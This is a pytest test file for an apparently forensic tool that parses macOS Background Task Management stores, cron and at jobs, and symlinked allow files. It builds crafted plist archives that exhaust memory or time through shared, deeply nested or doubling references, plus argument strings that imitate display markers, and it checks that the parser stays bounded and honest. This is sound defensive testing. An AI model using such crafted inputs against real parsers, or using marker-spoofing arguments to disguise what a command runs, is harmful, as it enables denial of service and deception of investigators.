    assert at["job 6 (queue B)"]["schedule"].startswith("batch: once the load average is under 1.5, from 2026-11-23")
    assert at["job 7 (queue b)"]["schedule"].startswith("batch:")
    assert "no '# mail' line" in at["job 7 (queue b)"]["note"]
    (output,) = [r for r in rows if r["kind"] == "at output"]
    assert "the output of an at job" in output["note"]
    (counter,) = [r for r in rows if r["kind"] == "at counter"]
    assert counter["label"] is None and "not the hex number" in counter["note"]


@pytest.mark.parametrize("on", [True, False])
def test_background_task_management_s_cron_switch(tmp_path, monkeypatch, on):
    """macOS 27.2.1 keeps the switch Apple's cron and atrun ask BTM about in uid -2's store: userSettings'
    enablementStatus, BTMSubsystemCron (research log 103). Off, every cron and at job says so."""
    import cdexp.macsched as M

    store = _archive(("BTMUserStore", {"records": [], "userIdentifier": "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE",
                                       "userSettings": ("BTMUserSettings", {
                                           "enablementStatus": ("dict", {"BTMSubsystemCron": on}), "generation": 75})}))
    where = f"{P.BTM_FOLDER}/BackgroundItems-v18-FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE.btm"
    assert P.btm_enablement(store) == {"BTMSubsystemCron": on}
    result = _mac_scheduled(tmp_path, monkeypatch, {where: store})
    rows = list(result.rows)
    assert any(n.startswith(f"Background Task Management has cron {'on' if on else 'off'}") and where in n
               for n in result.notes)
    assert M.BTM_NOTE not in result.notes
    jobs = [r for r in rows if r["kind"] in ("cron job", "at job")]
    marked = [r for r in jobs if "off in Background Task Management" in (r["disabled"] or "")]
    assert len(marked) == (0 if on else len(jobs)) and jobs


def test_a_store_with_no_settings_gives_no_switch():
    assert P.btm_enablement(_store([DAEMON], USER)) == {}


def _shared(depth: int, leaf="x", records: int = 1, relative: bool = False) -> bytes:
    """A keyed archive whose `name` is `depth` levels of values, each naming the level below twice: a few hundred bytes
    whose text is 2**depth leaves. With `relative`, a chain of URLs each based on, and relative to, the one before."""
    record = 3
    objects = ["$null", {"records": plistlib.UID(2)}, {"NS.objects": [plistlib.UID(record)] * records},
               {"name": plistlib.UID(4), "identifier": plistlib.UID(4)}]
    for i in range(depth):
        below = plistlib.UID(5 + i)
        objects.append({"NS.relative": below, "NS.base": below} if relative else {"NS.objects": [below, below]})
    objects.append(leaf)
    return plistlib.dumps({"$objects": objects, "$top": {"root": plistlib.UID(1)}}, fmt=plistlib.FMT_BINARY)


@pytest.mark.parametrize("depth", [20, 60, 400])
def test_a_store_naming_the_same_values_many_times_over_is_cut_and_says_so(depth):
    """A keyed archive's objects are shared, so its text can be far larger than the file: each field is given to
    MAX_FIELD_TEXT characters, counted before the text is built, whatever the depth; the cut is said in the field and
    in a note."""

    notes: list = []
    with at_most(4_000_000, P):             # a count: past its cut a field is walked no further (2 ** depth members)
        record = P.btm_records(_shared(depth), notes)[0]
    cut = P.CUT.format(limit=P.MAX_FIELD_TEXT)
    assert record["name"].endswith(cut) and len(record["name"]) == P.MAX_FIELD_TEXT + len(cut)
    if depth <= P.MAX_ARCHIVE_DEPTH - 4:
        assert record["name"].startswith("x, x, x") and len(notes) == 1
    else:                                   # past the depth bound as well: what is cut says so, and both are noted
        assert record["name"].startswith(f"{P.CUT_DEEP}, {P.CUT_DEEP}") and "nested deeper than" in notes[0]
    assert notes[-1:] == [f"2 field(s) cut: each is given to {P.MAX_FIELD_TEXT} characters at most, and the file's fields "
                     f"to {P.MAX_FILE_TEXT} in all (a crafted or damaged store names the same values many times over)"]


def test_values_with_no_text_are_bounded_by_their_separators():
    """Shared arrays of nothing have no text of their own, but every member after the first costs its separator, so
    the same bound stops them."""

    objects = ["$null", {"records": plistlib.UID(2)}, {"NS.objects": [plistlib.UID(3)]}, {"name": plistlib.UID(4)}]
    for i in range(60):
        objects.append({"NS.objects": [plistlib.UID(5 + i), plistlib.UID(5 + i)]})
    objects.append({"NS.objects": []})
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": plistlib.UID(1)}}, fmt=plistlib.FMT_BINARY)
    with at_most(2_500_000, P):             # a count: 2 ** 60 separators if the walk went past the cut
        record = P.btm_records(raw)[0]
    assert record["name"].endswith("the rest is not shown]")
    assert len(record["name"]) == P.MAX_FIELD_TEXT + len(P.CUT.format(limit=P.MAX_FIELD_TEXT))


def test_one_large_record_never_hides_the_records_after_it():
    """The commit security review of the first fix: records past a spent budget were not given, so a store's first
    record could hide every one after it. Every record is given, each text field with at least MIN_FIELD_TEXT
    characters whatever came before; the store's text is still bounded."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(38 + n) for n in range(300)] + [U(4)]},
               "unused", {"name": U(36), "identifier": U(37), "type": 0x10008}]
    for i in range(30):                                   # objects 5..34: each names the next twice
        objects.append({"NS.objects": [U(6 + i), U(6 + i)]})
    objects += ["x", "the later one", "16.org.example.later"]      # 35, 36, 37
    objects += [{"name": U(5), "identifier": U(5), "type": n} for n in range(300)]    # 300 different large records
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    notes: list = []
    records = P.btm_records(raw, notes)
    assert len(records) == 301                                              # none dropped
    last = records[-1]
    assert (last["name"], last["identifier"], last["type"]) == ("the later one", "16.org.example.later", 0x10008)
    total = sum(len(r["name"] or "") + len(r["identifier"] or "") for r in records)
    assert total <= P.MAX_FILE_TEXT + 602 * (P.MIN_FIELD_TEXT + 100)        # bounded all the same
    assert len(records[299]["name"]) < P.MIN_FIELD_TEXT + 100                # once spent: the minimum, and cut
    assert records[299]["name"].startswith("x, x") and "field(s) cut" in notes[-1]


def test_a_record_named_again_is_given_once_and_never_crowds_out_another():
    """The commit security review: a cap by position let padding hide a later record. The same record named again is
    counted, not given again; only different records count toward the store's cap, and past it the note says so."""
    U = plistlib.UID
    padded = ["$null", {"records": U(2)}, {"NS.objects": [U(3)] * 50_000 + [U(4)]}, {"type": 2, "identifier": U(5)},
              {"type": 0x10008, "identifier": U(6)}, "0.pad", "16.org.example.later"]
    notes: list = []
    kept = P.btm_records(plistlib.dumps({"$objects": padded, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY), notes)
    assert [r["identifier"] for r in kept] == ["0.pad", "16.org.example.later"]
    assert notes == ["49999 record(s) are one already given, named again by the store: each is given once"]
    many = ["$null", {"records": U(2)}, {"NS.objects": [U(3 + n) for n in range(P.MAX_BTM_RECORDS + 7)]}]
    many += [{"type": n} for n in range(P.MAX_BTM_RECORDS + 7)]
    notes = []
    kept = P.btm_records(plistlib.dumps({"$objects": many, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY), notes)
    assert len(kept) == P.MAX_BTM_RECORDS and notes[0].startswith("7 more different record(s) NOT GIVEN")


def test_ordinary_urls_past_the_archives_allowance_have_an_allowance_of_their_own():
    U = plistlib.UID
    count = 9_000                                         # 9,000 different URLs of 250 characters: 2.2 MB joined
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(4 + 2 * n) for n in range(count)]}, "file:///" + "p" * 242]
    for n in range(count):
        objects += [{"url": U(5 + 2 * n), "type": 2}, {"NS.relative": U(3), "NS.base": U(0)}]
    notes: list = []
    records = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY),
                            notes)
    given = sum(r["url"] != P.CUT_URL for r in records)
    assert len(records) == count and records[0]["url"].startswith("file:///ppp")
    assert 2 * (1 << 20) // 250 - 2 <= given <= 2 * (1 << 20) // 250 + 2          # two allowances of 1 MiB, no more
    assert any(" URL(s) not given" in n for n in notes)


def test_a_fields_bytes_are_not_converted_past_what_is_shown():
    """A data value is shown from its start: no more of it is converted than the field can hold."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3)]}, {"name": U(4)}, b"\x00" * (4 << 20)]
    import tracemalloc

    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    store = P.unarchive(raw)
    tracemalloc.start()
    name = P._text(store["records"][0]["name"])
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    assert peak < 2 << 20, peak                     # 4 MiB of data would be 16 MiB as text: not converted whole
    record = P.btm_records(raw)[0]
    assert record["name"] == name
    assert record["name"].startswith("b'\\x00\\x00") and record["name"].endswith("the rest is not shown]")
    assert len(record["name"]) == P.MAX_FIELD_TEXT + len(P.CUT.format(limit=P.MAX_FIELD_TEXT))


def test_urls_joined_past_the_archives_bound_are_cut_and_the_record_kept():
    """Each URL based on, and relative to, the one before doubles at every link: counted before the join. That URL is
    not given; the record's other fields, and the other records, are."""
    assert P.btm_records(_shared(10, leaf="u", relative=True))[0]["name"] == "u" * 1024     # within the bound
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]},
               {"identifier": U(29), "url": U(5), "type": 2}, {"identifier": U(30), "url": U(31)}]
    for i in range(22):                                   # objects 5..26
        objects.append({"NS.relative": U(6 + i), "NS.base": U(6 + i)})
    objects += ["u", "pad", "1.first", "2.second", {"NS.relative": U(32), "NS.base": U(0)}, "file:///Applications/A.app"]
    notes: list = []
    first, second = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}},
                                                 fmt=plistlib.FMT_BINARY), notes)
    assert (first["identifier"], first["url"], first["type"]) == ("1.first", P.CUT_URL, 2)
    assert (second["identifier"], second["path"]) == ("2.second", "/Applications/A.app")
    assert " URL(s) not given: the store's URL references join into more than" in notes[0]


def test_a_cut_store_is_noted_and_the_stores_after_it_are_still_read(tmp_path, monkeypatch):
    btm = "/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v18-"
    first, second = "11111111-2222-3333-4444-555555555555", USER
    contents = {
        btm + first + ".btm": _shared(200),
        btm + "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFD.btm": _shared(22, leaf="u", relative=True),
        btm + second + ".btm": _store([AGENT, CALCULATOR], USER),
        "/private/var/db/dslocal/nodes/Default/users/anone.moose.plist": plistlib.dumps(
            {"name": ["anone.moose"], "uid": ["501"], "generateduid": [USER]})}
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    session = types.SimpleNamespace(index=_index(tmp_path, contents), case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type="apfs", label="1:apfs4"))
    result = ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)
    rows = list(result.rows)
    said = "\n".join(result.notes)
    assert f"{first}.btm: 2 field(s) cut" in said                                   # cut, and said per file
    assert "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFD.btm: " in said and " URL(s) not given" in said   # cut, record given
    assert any(r["label"] == "com.apple.calculator" for r in rows)                  # the store after them: read
    assert all(len(str(v)) < P.MAX_FIELD_TEXT + 300 for r in rows for v in r.values())


def test_items_url_and_arguments_count_against_the_files_budget():
    """The commit security review of the first fix: items, url and path were given outside the budget."""
    U = plistlib.UID
    long = "i" * 40_000
    # one long string, named 1,500 times by one items array, and that record named 50 times: about 40 KB of file
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(9 + n) for n in range(50)]}, "unused",
               {"NS.objects": [U(5)] * 1500}, long, "x", {"NS.relative": U(5), "NS.base": U(8)}, "file:///"]
    objects += [{"identifier": U(6), "items": U(4), "url": U(7), "programArguments": U(4), "type": n}
                for n in range(50)]
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    assert len(raw) < 100_000
    notes: list = []
    records = P.btm_records(raw, notes)
    assert len(records) == 50
    total = sum(len(i) for r in records for i in r["items"]) + sum(
        len(r["url"] or "") + len(r["path"] or "") + len(r["arguments"] or "") for r in records)
    assert total <= P.MAX_FILE_TEXT + 2 * P.MAX_FIELD_TEXT + 50 * 11 * (P.MIN_FIELD_TEXT + 100)
    assert records[0]["url"].startswith("file:///iii") and records[0]["arguments"].startswith("iiii")
    assert records[0]["arguments"].endswith("more>") and records[0]["items"] == ["[and 1500 more]"]   # spent by then
    assert records[-1]["items"] == ["[and 1500 more]"] and records[-1]["identifier"] == "x"
    assert any("field(s) cut" in n for n in notes)


def test_a_list_named_by_every_record_does_not_get_a_minimum_for_each_member():
    """The commit security review of the second fix: a minimum for every member of every record's lists had no bound
    of its own (10,000 records naming one 1,000-member list). The whole store's text stays under a fixed bound."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3)] * P.MAX_BTM_RECORDS},
               {"identifier": U(5), "name": U(5), "items": U(4), "programArguments": U(4)},
               {"NS.objects": [U(5)] * 1000}, "m" * 300]
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    notes: list = []
    records = P.btm_records(raw, notes)
    assert len(records) == 1 and notes[0].startswith(f"{P.MAX_BTM_RECORDS - 1} record(s) are one already given")
    different = ["$null", {"records": U(2)}, {"NS.objects": [U(5 + n) for n in range(P.MAX_BTM_RECORDS)]},
                 {"NS.objects": [U(4)] * 1000}, "m" * 300]
    different += [{"identifier": U(4), "name": U(4), "items": U(3), "programArguments": U(3), "type": n}
                  for n in range(P.MAX_BTM_RECORDS)]
    records = P.btm_records(plistlib.dumps({"$objects": different, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))
    assert len(records) == P.MAX_BTM_RECORDS
    total = sum(len(r["name"] or "") + len(r["identifier"] or "") + len(r["arguments"] or "")
                + sum(len(i) for i in r["items"]) for r in records)
    assert total < P.MAX_FILE_TEXT + P.MAX_BTM_RECORDS * 11 * (P.MIN_FIELD_TEXT + 100)       # about 47 MB at most
    assert total < 16 << 20                                                                  # and here far less
    assert records[-1]["items"] == ["[and 1000 more]"] and records[-1]["name"].startswith("mmm")


def test_the_bounds_are_the_documented_ones():
    """docs/user-guide/cli.md, "persistence", states them: a change here is a change there."""
    assert (P.MAX_FIELD_TEXT, P.MAX_FILE_TEXT, P.MAX_ARCHIVE_TEXT) == (65_536, 8 << 20, 1 << 20)
    assert (P.MIN_FIELD_TEXT, P.MAX_BTM_RECORDS, P.MAX_LISTED) == (256, 10_000, 1000)
    guide = (Path(__file__).resolve().parent.parent / "docs" / "user-guide" / "cli.md").read_text(encoding="utf-8")
    assert "each field to 65,536 characters, and all fields of a store to 8 MiB of text" in guide


def test_every_program_argument_keeps_its_place():
    """The commit security review: an argument that is not text, or is empty, was left out of the command line shown,
    so what a record runs could be made to read as something else."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3)]}, {"programArguments": U(4), "type": 2},
               {"NS.objects": [U(5), U(6), U(7), U(8), U(9)]}, "/bin/sh", "", {"NS.objects": [U(10), U(10)]}, 7,
               "-c", "x"]
    record = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))[0]
    assert record["arguments"] == "/bin/sh '' <array:'x, x'> <int:7> -c"
    # a text argument that copies a marker is quoted, so it cannot be taken for one
    objects[8] = "<int: 7>"
    record = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))[0]
    assert record["arguments"] == "/bin/sh '' <array:'x, x'> '<int: 7>' -c"
    # and the text inside a marker cannot end it or pass for the arguments beside it
    objects[10] = "> 'a' <int:7"
    record = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))[0]
    assert record["arguments"] == "/bin/sh '' <array:'> '\"'\"'a'\"'\"' <int:7, > '\"'\"'a'\"'\"' <int:7'> '<int: 7>' -c"


def test_items_that_are_not_text_are_counted():
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3)]}, {"items": U(4), "type": 2},
               {"NS.objects": [U(5), U(6), U(7)]}, "16.org.example.item", 7, {"NS.objects": []}]
    record = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))[0]
    assert record["items"] == ["16.org.example.item", "[and 2 that are not text]"]


def test_empty_arguments_count_against_the_files_budget():
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(5 + n) for n in range(P.MAX_BTM_RECORDS)]},
               {"NS.objects": [U(4)] * 1000}, ""]
    objects += [{"programArguments": U(3), "type": n} for n in range(P.MAX_BTM_RECORDS)]
    records = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))
    assert len(records) == P.MAX_BTM_RECORDS and records[0]["arguments"].startswith("'' '' ''")
    assert sum(len(r["arguments"]) for r in records) < P.MAX_FILE_TEXT * 2 and records[-1]["arguments"] == \
        "<and 1000 more>"


@pytest.mark.parametrize("depth", [70, 1000, 5000])
def test_a_field_nested_too_deep_is_cut_and_the_record_after_it_is_given(depth):
    """The security review's verification of the first fix: a first record whose name is a chain of 1,000 references
    made the decoder raise, and the whole store, its second record with it, was reported as not read. The value past
    MAX_ARCHIVE_DEPTH is cut alone, with a note; the record's other fields and the record after it are given."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]}, {"name": U(5), "type": 2},
               {"name": U(6 + depth), "identifier": U(7 + depth), "type": 8}]
    for i in range(depth):
        objects.append({"NS.objects": [U(6 + i)]})
    objects += ["x", "later benign", "org.example.later"]
    notes: list = []
    first, later = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}},
                                                fmt=plistlib.FMT_BINARY), notes)
    assert first["name"] == P.CUT_DEEP and first["type"] == 2
    assert (later["name"], later["identifier"], later["type"]) == ("later benign", "org.example.later", 8)
    assert notes == [f"1 value(s) cut: nested deeper than {P.MAX_ARCHIVE_DEPTH} references, which no store macOS "
                     f"wrote is (crafted or damaged); the fields and records around them are given"]


def test_nesting_within_the_bound_is_whole_and_a_cycle_is_not_called_deep():
    U = plistlib.UID
    depth = P.MAX_ARCHIVE_DEPTH - 6                       # the root, records, record and its name come first
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]}, {"name": U(5)}, {"name": U(4), "type": 8}]
    for i in range(depth):
        objects.append({"NS.objects": [U(6 + i)]})
    objects.append("x")
    notes: list = []
    first, looped = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}},
                                                 fmt=plistlib.FMT_BINARY), notes)
    assert first["name"] == "x" and notes == []           # nothing cut: within the bound
    assert looped["name"] is None and looped["type"] == 8  # a record naming itself: no value, and no "deep" note
    assert P.MAX_ARCHIVE_DEPTH == 64


def test_a_store_cut_for_depth_is_noted_and_its_other_records_listed(tmp_path, monkeypatch):
    U = plistlib.UID
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]}, {"name": U(5), "type": 2},
               {"name": U(1006), "identifier": U(1007), "type": 0x10008, "url": U(1008)}]
    objects += [{"NS.objects": [U(6 + i)]} for i in range(1000)]
    objects += ["x", "later benign", "16.org.example.later",
                {"NS.relative": U(1009), "NS.base": U(0)}, "file:///Library/LaunchAgents/org.example.later.plist"]
    btm = "/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v18-"
    contents = {btm + USER + ".btm": plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}},
                                                    fmt=plistlib.FMT_BINARY),
                "/private/var/db/dslocal/nodes/Default/users/anone.moose.plist": plistlib.dumps(
                    {"name": ["anone.moose"], "uid": ["501"], "generateduid": [USER]})}
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([contents[row["path"]]]))
    session = types.SimpleNamespace(index=_index(tmp_path, contents), case_insensitive=True, disk=None,
                                    volume=types.SimpleNamespace(fs_type="apfs", label="1:apfs4"))
    result = ops.run_persistence(session, types.SimpleNamespace(), lambda m: None)
    rows = list(result.rows)
    assert any(r["label"] == "16.org.example.later" for r in rows)          # the record after the deep one
    said = "\n".join(result.notes)
    assert f"{USER}.btm: 1 value(s) cut: nested deeper than 64 references" in said and "not read" not in said


def test_a_value_cut_for_one_record_is_whole_for_a_record_that_reaches_it_within_the_bound():
    """The commit security review of the depth bound: the value of an object above a cut was kept for every way of
    reaching it, so a first record with a long chain decided what a later record's shorter way to the same object
    showed. A value with a cut below it is kept for its depth only."""
    U = plistlib.UID
    depth = 70
    #  record one's name is the top of the chain; record two's name enters the chain 60 links further down
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]}, {"name": U(5), "type": 2},
               {"name": U(5 + 60), "type": 8}]
    for i in range(depth):
        objects.append({"NS.objects": [U(6 + i)]})
    objects.append("the value at the end")
    notes: list = []
    first, second = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}},
                                                 fmt=plistlib.FMT_BINARY), notes)
    assert first["name"] == P.CUT_DEEP                     # 70 links from the first record: cut
    assert second["name"] == "the value at the end"         # 10 links from the second: whole
    assert len(notes) == 1 and notes[0].startswith("1 value(s) cut: nested deeper than")


def test_a_depth_cut_is_bounded_work_when_every_level_names_the_next_twice():

    # a count: what lies above a cut is kept for its depth. Without that it took 5 s, inside the 10 this was
    with at_most(400_000, P):
        record = P.btm_records(_shared(3000))[0]
    assert record["name"].startswith(P.CUT_DEEP)


def test_a_reader_that_does_not_report_cuts_refuses_an_archive_nested_too_deep():
    """Another reader of keyed archives (the shared file lists) takes no notes of cuts: a marker there would be an
    item left out without a word, so the archive is refused, which its caller reports for the file."""
    U = plistlib.UID
    objects = ["$null", {"items": U(2)}] + [{"NS.objects": [U(3 + i)]} for i in range(200)] + ["x"]
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    with pytest.raises(ValueError, match="nested deeper than 64 references"):
        P.unarchive(raw)
    assert P.btm_enablement(raw) == {}


def test_many_different_values_cut_for_depth_cost_time_in_proportion():
    """The security review's second verification: each object cut for depth was looked up in a growing list, so
    40,000 of them took 16 times as long as 10,000. They are kept in a set: the list is never searched (a count of
    searches, not a growth in seconds, which other work on a machine moves)."""

    U = plistlib.UID

    def raw_of(count: int) -> bytes:
        objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3)]}, {"name": U(4)}]
        for i in range(60):
            objects.append({"NS.objects": [U(5 + i)]})
        objects.append({"NS.objects": [U(65 + i) for i in range(count)]})
        objects.extend(["x"] * count)
        return plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)

    notes: list = []
    records = P.btm_records(raw_of(20_000), notes)
    assert len(records) == 1 and notes[0].startswith("20000 value(s) cut")

    class Cuts(list):                   # the caller's list of what was cut: added to, never searched
        def __contains__(self, item):
            raise AssertionError("a value cut for depth is looked up in the list of them")
    deep = Cuts()
    P.unarchive(raw_of(20_000), deep=deep)
    assert len(deep) == 20_000


def test_a_wide_array_reached_at_many_depths_is_bounded_work_and_the_next_record_is_given():
    """Found after the security review's second verification: an array of 400,000 references, reached at each of 59
    depths with a depth cut below it, cost 59 times its size (5 s for 800 KB of archive). The references followed
    for one store are bounded; past the bound a value is cut and said so, and each record after is still resolved
    with a minimum of its own."""

    U = plistlib.UID
    fan, chain = 400_000, 59
    objects = ["$null", {"records": U(2)}, {"NS.objects": [U(3), U(4)]}, {"name": U(8), "type": 2},
               {"name": U(5), "identifier": U(6), "type": 8, "url": U(7)}, "later benign", "16.org.example.later",
               {"NS.relative": U(5), "NS.base": U(0)}]
    wide = 8 + chain
    for i in range(chain):                                  # 8..66: each names the wide array, and the next
        objects.append({"NS.objects": [U(wide), U(9 + i) if i < chain - 1 else U(wide)]})
    objects.append({"NS.objects": [U(wide + 1)] * fan})     # the wide array: every member the top of a deep chain
    objects += [{"NS.objects": [U(wide + 2 + i)]} for i in range(70)] + ["x"]
    raw = plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY)
    notes: list = []
    with at_most(90_000_000, P):             # a count of the references followed: it grew with the array
        first, later = P.btm_records(raw, notes)
    assert first["type"] == 2 and first["name"].endswith("the rest is not shown]")
    assert (later["name"], later["identifier"], later["type"]) == ("later benign", "16.org.example.later", 8)
    assert any(f"more than {P.MAX_ARCHIVE_WORK} references to follow" in n for n in notes)
    assert (P.MAX_ARCHIVE_WORK, P.MIN_RECORD_WORK) == (2_000_000, 2_000)
    with pytest.raises(ValueError, match="not an archive macOS wrote"):
        P.unarchive(raw)                                    # a reader that reports no cuts: refused (here for depth)
    flat = ["$null", {"NS.objects": [U(2)] * (P.MAX_ARCHIVE_WORK + 10)}, "x"]
    with pytest.raises(ValueError, match=f"more than {P.MAX_ARCHIVE_WORK} references to follow"):
        P.unarchive(plistlib.dumps({"$objects": flat, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY))


def test_members_that_are_not_records_count_toward_the_stores_bound():
    """The commit security review: a member that resolved to something else was never counted, and one written in
    place had no reference to count, so the minimum of work each record gets was handed out without bound."""
    U = plistlib.UID
    objects = ["$null", {"records": U(2)},
               {"NS.objects": [U(3 + n) for n in range(P.MAX_BTM_RECORDS + 5)] + [{"type": 9}, "in place"]}]
    objects += ["not a record"] * (P.MAX_BTM_RECORDS - 1) + [{"type": 2, "identifier": U(0)}] + ["x"] * 5
    notes: list = []
    kept = P.btm_records(plistlib.dumps({"$objects": objects, "$top": {"root": U(1)}}, fmt=plistlib.FMT_BINARY), notes)
    assert [r["type"] for r in kept] == [2]                 # the one record among the first MAX_BTM_RECORDS members
    assert any(n.startswith(f"{P.MAX_BTM_RECORDS - 1 + 2} member(s) of the store's records are not records")
               for n in notes)
    assert any(n.startswith("5 more different record(s) NOT GIVEN") for n in notes)


def test_a_btm_store_with_an_odd_name_a_spaced_url_or_an_infinite_date_is_read():
    """The engineering review's D-421 (2026-12-15): a store named BackgroundItems-v4-...-AAAAZZZZZZZZ.btm raised out of
    store_uid's int(), ending the whole analysis; a file URL was not unquoted, so an app with a space in its name
    (My%20App.app) was then reported gone; and an infinite or NaN date raised and lost the whole store."""
    assert P.store_uid("BackgroundItems-v4-FFFFEEEE-DDDD-CCCC-BBBB-AAAAZZZZZZZZ.btm") is None
    spaced = _record(container="Someone", disposition=3, identifier="2.com.example.myapp", name="My App", type=2,
                     url=("url", "file:///Applications/My%20App.app/"), lastUseDate=("date", float("inf")),
                     uuid=("uuid", "99999999222233334444555555555555"))
    (record,) = [r for r in P.btm_records(_store([spaced], "FFFFEEEE-DDDD-CCCC-BBBB-AAAAFFFFFFFE"))
                 if r.get("identifier") == "2.com.example.myapp"]
    assert record["path"] == "/Applications/My App.app"
    assert P.cocoa_ns(float("inf")) is None and P.cocoa_ns(float("nan")) is None and P.cocoa_ns(1.0) is not None


def test_an_allow_file_linked_with_dot_dot_is_followed(tmp_path, monkeypatch):
    """The engineering review's D-430 (2026-12-15): macsched._resolve joined a relative link to its folder and looked
    the result up as it was, so ../../etc/cron.allow (from /private/var/at) was never found and the note said its
    target was not on the volume. The joined path is normalised."""
    result = _with_links(tmp_path, monkeypatch, {"/private/etc/cron.allow": b"eve\n"},
                         {"/private/var/at/cron.allow": "../../etc/cron.allow"})
    rows = {(r["kind"], r["label"]): r for r in result.rows}
    eve = rows[("cron allow", "eve")]
    assert eve["disabled"] == "allowed to use cron" and "not on this volume" not in eve["note"]


def test_a_link_through_a_linked_folder_is_resolved_as_the_kernel_does(tmp_path, monkeypatch):
    """Our commit security review of 91f5ef73: normalising the joined text treated ".." lexically, so a link through a
    linked folder (cron.allow -> link/../../etc/cron.allow, link -> /opt/deep/dir) named /private/var/etc/cron.allow,
    where the system reads /opt/etc/cron.allow. Links are followed a component at a time (linkpath), as the kernel
    does; each file here names another user, so the one read shows which was taken."""
    from cdexp import linkpath

    result = _with_links(tmp_path, monkeypatch, {"/opt/etc/cron.allow": b"kernel\n",
                                                 "/private/var/etc/cron.allow": b"lexical\n",
                                                 "/opt/deep/dir/placeholder": b""},
                         {"/private/var/at/cron.allow": "link/../../etc/cron.allow",
                          "/private/var/at/link": "/opt/deep/dir"})
    users = {r["label"] for r in result.rows if r["kind"] == "cron allow"}
    assert "kernel" in users and "lexical" not in users, users
    rows = {"/a": {"kind": "symlink", "link": "/a"}}
    assert linkpath.resolve(rows.get, "/a", 8) == (None, "more than 8 links")


def test_a_link_walk_stops_at_a_missing_folder_or_a_file_as_the_kernel_does():
    """Our commit security review of de61eb15: a missing component with others after it was taken as it was, so
    /missing/../etc/x named /etc/x, where the kernel stops (ENOENT); and a file used as a folder (ENOTDIR) likewise.
    Only the last component may be missing."""
    from cdexp import linkpath

    rows = {"/etc": {"kind": "dir", "link": None}, "/etc/x": {"kind": "file", "link": None},
            "/etc/hosts": {"kind": "file", "link": None}}
    assert linkpath.resolve(rows.get, "/missing/../etc/x", 8) == (None, "/missing is not on this volume")
    assert linkpath.resolve(rows.get, "/etc/hosts/../x", 8) == (None, "/etc/hosts is not a folder")
    assert linkpath.resolve(rows.get, "/etc/new", 8) == ("/etc/new", "")       # the last one may be missing


def test_a_windows_in_a_folder_of_a_macs_volume_is_said(tmp_path, monkeypatch):
    rows, result = _persistence_of(tmp_path, monkeypatch, {
        "/System/Library/a.txt": b"x", "/private/etc/passwd": b"x", "/case/C/Windows/System32/config/SOFTWARE": b"x"}, "apfs")
    assert rows == [] and result.summary["no_rows"] == "not read" and "/case/C/Windows/System32/config/SOFTWARE: not read" in result.notes[0]
    assert any(n.startswith("macOS: 0 rows: ") and "launchd jobs" in n for n in result.notes) and not any("Linux in" in n for n in result.notes)


def test_a_file_named_config_is_no_system_in_a_folder(tmp_path, monkeypatch):
    rows, result = _persistence_of(tmp_path, monkeypatch, {"/C/Windows/System32/config": b"x", "/L/etc/passwd/a": b"x"})
    assert rows == [] and "none found" in result.notes[0] and not any("looks at the root" in n for n in result.notes)
